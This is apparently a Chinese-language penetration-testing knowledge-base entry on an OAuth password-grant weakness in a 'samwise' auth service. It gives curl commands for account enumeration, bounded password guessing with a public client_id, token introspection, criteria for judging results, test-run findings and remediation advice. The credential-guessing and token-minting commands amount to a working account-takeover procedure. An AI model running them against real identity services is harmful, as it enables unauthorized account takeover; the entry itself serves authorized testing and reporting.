# samwise 认证服务 · password grant 弱口令换 token

> 与 KB 798（同端点 /v2/token 的**账号存在性枚举**，info-leak/CWE-204）互为上下游：
> 798 负责「这个账号存不存在」，本条负责「存在之后口令能不能打穿、拿到的 token 是不是真的」。
> 两条不要混写，判据与修复面不同。

## 一句话

公开 client_id（免 secret）+ 已存在账号 + 常见口令 → `POST /v2/token` 直接返回 user-level
access_token 和一年期 id_token；`POST /v2/introspect` 回验 `active:true`，并顺带回吐用户
`sub`、`nd_prc[].pid` 与用户数据服务地址。

## 前置条件

- HTTPS 可达目标 samwise 认证域（形态 `auth.<corp>-test.com`，同类产品常见 `auth.* / id.* / *.test`）。
- 无需 Cookie / 会话 / CSRF / client_secret。
- `client_id` 用目标前端登录跳转或 JS 里的**公开客户端 id**（本环境为 `NEXTDOOR-WEB`）。
- 目标账号必须存在于该用户库 —— 先用 KB 798 的 oracle 确认，否则每发都是 404 not_found，白打。
- 本机有 TUN / 全局代理时务必加 `--noproxy '*'`（必要时 `--resolve` 钉真实 A 记录），
  否则会拿到代理层假 404 而误判「账号不存在」。
- 节奏：2–2.5s / 发；同源连续约 10 发触发 `429 too_many_requests`。429 不计入结论。

## 请求 / 命令

```bash
AUTH_HOST=auth.<corp>-test.com
CLIENT=<PUBLIC_CLIENT_ID>        # 例：NEXTDOOR-WEB，免 client_secret
USER=admin@<corp>.com

# 1) 阴性基线：不存在账号
curl.exe -sS -D - --noproxy '*' -X POST "https://$AUTH_HOST/v2/token" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=password' --data-urlencode "client_id=$CLIENT" \
  --data-urlencode "username=zzz_nouser_$(date +%s)@example.com" \
  --data-urlencode 'password=WrongPass123' --data-urlencode 'scope=openid'
# 期望 404 {"error":"not_found","error_description":"Email or phone number not found."}

# 2) 存在性：只换 username
#    400 {"error":"invalid_grant"} = 存在（已到口令校验分支）
#    404 {"error":"not_found"}     = 不存在

# 3) 打口令（有界，命中即停）
curl.exe -sS -D - --noproxy '*' -X POST "https://$AUTH_HOST/v2/token" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=password' --data-urlencode "client_id=$CLIENT" \
  --data-urlencode "username=$USER" \
  --data-urlencode 'password=password' \
  --data-urlencode 'scope=openid email'

# 命中响应（凭据一律脱敏）：
# HTTP/1.1 200 OK
# {"access_token":"<REDACTED>","token_type":"Bearer",
#  "id_token":"eyJhbGciOiJSUzI1NiIsImtpZCI6...<REDACTED>","expires_in":31536000}

# 4) 回验
curl.exe -sS --noproxy '*' -X POST "https://$AUTH_HOST/v2/introspect" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "token=<access_token>" --data-urlencode "client_id=$CLIENT"
# HTTP/1.1 200 OK
# {"active":true,"aud":["<CLIENT>","<corp>"],"client_id":"<CLIENT>",
#  "exp":1825534225,"iat":1793998225,"iss":"https://<AUTH_HOST>",
#  "nd_prc":[{"country":"US","pid":"<PID>","url":"https://user.<corp>-test.com/v1/profile/<PID>"}],
#  "scope":"openid email","sub":"<SUB>"}
```

id_token 是 RS256 JWT，payload 里同样带 `sub` / `nd_prc`，**不验签直接 base64 解码**即可离线确认身份。

## 判据

| 现象 | 结论 |
|---|---|
| `/v2/token` 200 且含 `access_token` + `expires_in` | 口令命中，服务端签发的是 **user-level** token（不是 client token） |
| `/v2/introspect` → `active:true` 且 `sub`/`nd_prc` 有值 | 真凭据成立，可写进报告 |
| introspect `active:false` 或空体 | 不算数：可能 token 已被吊销、或 client_id 与签发 client 不匹配 |
| 20 条有界字典内全 `400 invalid_grant` | 该账号口令不在字典里；换账号/换字典，别升级成无限爆破 |
| 目标账号全 `404 not_found` | 账号不存在，先修正用户名（注意可能是手机号形式 `+1...`） |

## 本次实测取值（供对照，复用时全部替换）

- 3 账号 × 20 口令，2.2s 间隔：两个账号全 `400 invalid_grant`；`admin@<corp>.com` **仅** `password` 命中，其余 19 个全 400。
- 同一口令重放共 6 次登录，6/6 返回 200 → 排除偶发与缓存。
- 服务端未做失败锁定、未做强口令策略（该测试库的口令策略明显未同步生产要求）。
- introspect 返回 `exp-iat = 31536000`，id_token / access_token 有效期均约 1 年。
- `nd_prc[0].pid` 是**另一个** ID（profile id），与 `sub`（用户 id）不是同一个值，两个都记下来。

## 影响边界（别夸大）

- 该 token 打同 host 的 `GET /v2/users`、`GET /v2/user` 均为 **401 空体** ——
  认证 host 不承载用户数据面，别在这里下「已拖用户资料」的结论。
- 真正的数据面是 introspect 回吐的 `nd_prc[].url`（`user.<corp>-test.com/v1/profile/<pid>`），
  需另行确认其鉴权口径。
- 本条实际拿到的是：**测试 IdP 的账号接管 + 用户身份/pid 映射**，尚未直接读到他人手机号。
  报告按弱口令 / CWE-521（配合会话凭据泄露）归类。
- 附带观察（本轮证据块未留原始响应，复用前自行打一发确认）：该公开 client 未限制 grant 类型，
  `grant_type=client_credentials&client_id=<CLIENT>&scope=openid` 可免 secret 铸 client token；
  另有记录称用户 token 的 `scope` 可自报（`users.read` / `admin`）。
  **不要因为 scope 里写着 admin 就断言越权**，一律以实际接口回显为准。

## 失败 / 常见误判原因

- 每个用户名都 `404 not_found` → 大概率是代理层假 404，或 client_id 与目标环境不匹配；先修网络/钉 Host。
- 返回 HTML（`Server: cloudfront/nginx`）而不是应用 JSON → 打偏到 CDN，不是应用分支。
- `invalid_client` → client_id 错或该 client 需要 secret，换从前端捞到的另一个公开 client。
- 200 就收工不回 introspect → 可能拿到的是过期/无效 token，报告会翻车。
- 无节制喷洒 → 触发 429 甚至把测试 IdP 打挂/被告警；保持有界（每账号 ≤20，总 ≤60）并记账。
- 拿到 token 直接去 auth host 读用户 → 401，误判为「token 无效」；实际是数据面在别的子域。

## 修复建议（写报告用）

关闭生产/测试环境的 password grant 或至少对其启用失败锁定与强口令策略；
禁止公开 client 使用 password / client_credentials；缩短 id_token 有效期；
`/v2/introspect` 要求 client 认证；把测试环境与生产用户库隔离。